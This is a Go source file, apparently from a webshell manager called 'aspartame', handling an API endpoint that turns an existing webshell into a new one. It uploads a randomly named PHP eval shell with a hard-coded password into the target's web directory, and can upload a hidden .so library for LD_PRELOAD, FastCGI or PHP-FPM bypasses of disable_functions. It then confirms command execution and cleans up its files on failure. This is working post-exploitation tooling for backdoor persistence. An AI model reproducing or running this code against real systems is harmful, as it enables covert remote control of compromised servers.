// bypass_create.go 处理 /api/php-bypass/create-card：
// 在目标同目录生成随机名 eval 壳（密码 aspartame），按需上传 .so，验证手法可用后才建卡片。
package api

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"net/url"
	"path"
	"path/filepath"
	"strings"
	"time"

	"aspartame/internal/engine"
	"aspartame/internal/engine/bypass"
	"aspartame/internal/engine/fileops"
	"aspartame/internal/engine/generator"
	"aspartame/internal/engine/privesc"
	"aspartame/internal/model"
)

// bypassUpload 注册一次目标端上传并上报进度；transferID 由前端在请求头带上。
func (s *Server) bypassUpload(ctx context.Context, card *model.Card, remote string, data []byte, transferID string) fileops.OpResult {
	cctx, t := s.beginTransfer(ctx, fileops.SinkSpec{
		ID: transferID, Kind: fileops.KindUpload, Card: card.Name, Path: remote,
		Name: filepath.Base(remote), Total: int64(len(data)),
	})
	defer t.End(errTransferAbort)
	res := s.engine.Files().Upload(cctx, card, remote, data, true, t.Progress)
	fileops.EndWith(t, res)
	return res
}

// handlePhpBypassCreateCard 处理 POST /api/php-bypass/create-card（multipart）。
func (s *Server) handlePhpBypassCreateCard(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	r.Body = http.MaxBytesReader(w, r.Body, 64<<20)
	if err := r.ParseMultipartForm(8 << 20); err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "读取表单失败: " + err.Error()})
		return
	}
	sourceName := strings.TrimSpace(r.FormValue("name"))
	methodID := strings.TrimSpace(r.FormValue("method"))
	method := bypass.MethodByID(methodID)
	if method == nil || method.Category == "direct" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "请选择可绕过的具体手法"})
		return
	}
	if methodID == "m_dl" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false,
			"message": "dl() 需要与目标 PHP 版本/ABI 完全匹配的扩展 .so，暂未接入；请改用 LD_PRELOAD 或无文件手法"})
		return
	}
	source, err := s.store.GetCardByName(r.Context(), sourceName)
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "源卡片不存在: " + sourceName})
		return
	}
	if !strings.EqualFold(strings.TrimSpace(source.Type), "PHP") {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "只有 PHP 卡片支持该操作"})
		return
	}

	ctx, cancel := context.WithTimeout(r.Context(), 2*time.Minute)
	defer cancel()
	// 新壳按 siblingURL 装到源壳同 URL 目录，故物理目录必须与源 URL 校准：
	// 不信任卡片缓存（可能是旧错误探针值），先用已验证的 Workspace() 复探。
	dir := fileops.StripShellFilename(strings.TrimSpace(source.WebshellDir))
	if ws, werr := s.engine.Files().Workspace(ctx, source); werr == nil && strings.TrimSpace(ws) != "" {
		dir = fileops.StripShellFilename(strings.TrimSpace(ws))
	}
	if strings.TrimSpace(dir) == "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "无法获取目标可写目录"})
		return
	}
	dir = strings.TrimRight(dir, "/\\")
	token := randToken(6)
	tid := transferID(r)
	evalName := "eval_" + token + ".php"
	evalRemote := privesc.RemoteJoin(dir, evalName)
	slog.Debug("bypass: 创建卡片开始", "source", source.Name, "method", methodID,
		"dir", dir, "eval", evalRemote, "proxy", r.FormValue("proxy"))
	up := s.bypassUpload(ctx, source, evalRemote, []byte(generator.PHPEvalShell("aspartame")), tid)
	if !up.Success {
		slog.Warn("bypass: 上传 eval 壳失败", "source", source.Name, "remote", evalRemote, "msg", up.Message)
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传 eval 壳失败: " + up.Message})
		return
	}
	var soRemote, cgiRemote string
	success := false
	cleanupAll := func() {
		cctx, ccancel := context.WithTimeout(context.Background(), 20*time.Second)
		defer ccancel()
		_ = s.engine.Files().Delete(cctx, source, evalRemote, false)
		if soRemote != "" {
			_ = s.engine.Files().Delete(cctx, source, soRemote, false)
		}
		if cgiRemote != "" {
			_ = s.engine.Files().Delete(cctx, source, cgiRemote, false)
		}
	}
	defer func() {
		if !success {
			cleanupAll()
		}
	}()

	var files []string
	switch {
	case bypass.MethodNeedsSO(methodID), bypass.MethodNeedsExtensionSO(methodID):
		needExtension := bypass.MethodNeedsExtensionSO(methodID)
		if file, _, ferr := r.FormFile("file"); ferr == nil {
			defer file.Close()
			data, rerr := io.ReadAll(io.LimitReader(file, 32<<20))
			if rerr != nil || len(data) == 0 {
				writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "读取 .so 失败或文件为空"})
				return
			}
			soRemote = privesc.RemoteJoin(dir, ".a"+randToken(8)+".so")
			soUp := s.bypassUpload(ctx, source, soRemote, data, tid)
			if !soUp.Success {
				writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传 .so 失败: " + soUp.Message})
				return
			}
		} else if lp := strings.TrimSpace(r.FormValue("localPath")); lp != "" {
			// 自绘文件选择器：只传本机路径，服务端直接读盘。
			data, _, lerr := readLocalUpload(lp, 32<<20)
			if lerr != nil {
				writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "读取 .so 失败: " + lerr.Error()})
				return
			}
			soRemote = privesc.RemoteJoin(dir, ".a"+randToken(8)+".so")
			soUp := s.bypassUpload(ctx, source, soRemote, data, tid)
			if !soUp.Success {
				writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传 .so 失败: " + soUp.Message})
				return
			}
		} else if needExtension && strings.TrimSpace(r.FormValue("soURL")) == "" {
			// 扩展 .so 必须与目标 PHP ABI 匹配，不能回退到默认的 LD_PRELOAD 库。
			writeJSON(w, http.StatusOK, map[string]any{"success": false,
				"message": "FastCGI 扩展加载需要手动导入与目标 PHP ABI 匹配的扩展 .so（导出 hello_world），不能使用默认 LD_PRELOAD 库"})
			return
		} else {
			// 没手动选文件：按默认 GitHub 地址下载到 tools/bypass 缓存（支持 10809 代理）。
			soRemote, err = s.prepareRemoteSO(ctx, source, r.FormValue("soURL"), r.FormValue("proxy"), tid)
			if err != nil {
				writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
				return
			}
		}
		files = append(files, soRemote)
	case methodID == "m_modcgi":
		// 脚本名固定下来写进卡片，后续命令复用同一个 CGI 文件。
		cgiName := bypass.ModCgiScriptName(dir + "/" + evalName)
		cgiRemote = privesc.RemoteJoin(dir, cgiName)
		files = []string{cgiName, bypass.ModCgiScriptURL(source.URL, cgiName)}
	case methodID == "m_fpm":
		// 新壳密码固定为 aspartame（payload 内置），这里补源壳密码，兼容回退验证。
		files = []string{source.Password}
	}

	newURL := strings.TrimSpace(r.FormValue("newURL"))
	if newURL == "" {
		newURL, err = siblingURL(source.URL, evalName)
		if err != nil {
			writeJSON(w, http.StatusOK, map[string]any{"success": false,
				"message": "无法从当前 URL 推导新壳地址，请在表单里填写新壳 URL"})
			return
		}
	}
	filesJSON := ""
	if len(files) > 0 {
		raw, _ := json.Marshal(files)
		filesJSON = string(raw)
	}
	trigger := strings.TrimSpace(r.FormValue("trigger"))

	verifyCard := func(c *model.Card) (bool, string) {
		marker := "ASPARTAME_BYPASS_" + strings.ToUpper(randToken(8))
		methodFiles := files
		// m_fpm 的 files[0] 是当前 shell 的 $_POST 字段名：新 eval 壳是
		// aspartame，回退源壳时必须用源卡密码，不能统一用 files 里的源卡密码。
		if methodID == "m_fpm" {
			methodFiles = []string{c.Password}
		}
		payload := bypass.BuildPayloadWith(methodID, "echo "+marker, methodFiles, trigger)
		// 必须用 RawPayload 只验证「当前选中的手法」：不能走 engine.Exec 的
		// 固定手法回退/自动绕过，否则 m_filteruaf 成功会把别的无效手法也判成通过。
		resp := s.engine.Exec(ctx, c, "", engine.ExecOptions{
			RawPayload: payload, SkipTranslate: true, Timeout: 25 * time.Second,
		})
		if resp == nil {
			return false, "空响应"
		}
		if resp.OK && strings.Contains(resp.Body, marker) && !engine.LooksLikeBypassFailure(resp.Body) {
			return true, ""
		}
		detail := strings.TrimSpace(resp.Body)
		if detail == "" && resp.Err != nil {
			detail = resp.Err.Error()
		}
		return false, clipText(detail, 500)
	}

	tmp := &model.Card{
		Name: "bypass-verify", URL: newURL, Password: "aspartame", Type: "PHP",
		Charset: "UTF-8", Encryptor: "",
		BypassMethod: methodID, BypassFiles: filesJSON, BypassTrigger: trigger,
	}
	slog.Debug("bypass: 验证新卡片", "source", source.Name, "method", methodID,
		"url", newURL, "files", filesJSON, "trigger", trigger)
	ok, detail := verifyCard(tmp)
	usedFallback := false
	if !ok {
		// CTFHub 等目标可能不允许/路由新文件；退回源 shell 验证一次。
		fb := *source
		fb.BypassMethod, fb.BypassFiles, fb.BypassTrigger = methodID, filesJSON, trigger
		fb.AvailableExecFunc = "none"
		slog.Debug("bypass: 新壳验证失败，尝试源 shell", "source", source.Name, "method", methodID, "detail", detail)
		if ok2, detail2 := verifyCard(&fb); ok2 {
			usedFallback = true
			_ = s.engine.Files().Delete(ctx, source, evalRemote, false) // 保留 .so
		} else {
			slog.Warn("bypass: 新卡片验证失败", "source", source.Name, "method", methodID,
				"url", newURL, "detail", detail, "fallback", detail2)
			writeJSON(w, http.StatusOK, map[string]any{
				"success": false,
				"message": "验证失败，未创建卡片（新壳：" + clipText(detail, 300) +
					"；源壳：" + clipText(detail2, 300) + "）",
				"newURL": newURL,
			})
			return
		}
	}

	newName := strings.TrimSpace(r.FormValue("newName"))
	if newName == "" {
		newName = source.Name + " [" + method.Label + "]"
	}
	newName = s.uniqueCardName(r.Context(), newName)
	card := &model.Card{
		Name: newName, URL: newURL, Password: "aspartame", Type: "PHP", Charset: "UTF-8", Encryptor: "",
		OS: source.OS, LastOnlineTime: time.Now().Format("2006-01-02 15:04:05"),
		AspartameVersion: source.AspartameVersion,
		Remark:           "PHP bypass: " + method.Label, Group: source.Group,
		UseProxy: source.UseProxy, ProxyHost: source.ProxyHost, ProxyPort: source.ProxyPort,
		ProxyUsername: source.ProxyUsername, ProxyPassword: source.ProxyPassword,
		ProxyTemplateName: source.ProxyTemplateName, CustomHeader: source.CustomHeader,
		WebshellDir: dir, AvailableExecFunc: "none",
		BypassMethod: methodID, BypassFiles: filesJSON, BypassTrigger: trigger,
	}
	if usedFallback {
		card.URL = source.URL
		card.Password = source.Password
		card.Encryptor = source.Encryptor
		card.Charset = source.Charset
	}
	// m_fpm 的 payload 需要当前卡片的表单字段名；必须在最终密码确定后重算。
	if methodID == "m_fpm" {
		files = []string{card.Password}
		if raw, err := json.Marshal(files); err == nil {
			filesJSON = string(raw)
		}
	}
	card.BypassFiles = filesJSON
	if _, err := s.store.AddCard(r.Context(), card); err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "创建卡片失败: " + err.Error()})
		return
	}
	success = true
	msg := "已验证并创建卡片"
	if usedFallback {
		msg = "新壳不可访问，已复用源 shell 并创建卡片"
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": true, "message": msg, "name": newName, "url": card.URL,
		"method": methodID, "files": filesJSON, "trigger": trigger,
	})
}

func siblingURL(raw, filename string) (string, error) {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil || u.Scheme == "" || u.Host == "" {
		return "", fmt.Errorf("invalid url")
	}
	dir := path.Dir(u.Path)
	if dir == "." {
		dir = "/"
	}
	u.Path = path.Join(dir, filename)
	u.RawQuery = ""
	u.Fragment = ""
	return u.String(), nil
}

func randToken(n int) string {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())
	}
	return hex.EncodeToString(b)
}

func (s *Server) uniqueCardName(ctx context.Context, base string) string {
	name := base
	for i := 2; i < 1000; i++ {
		if _, err := s.store.GetCardByName(ctx, name); err != nil {
			return name
		}
		name = fmt.Sprintf("%s-%d", base, i)
	}
	return fmt.Sprintf("%s-%d", base, time.Now().UnixNano())
}
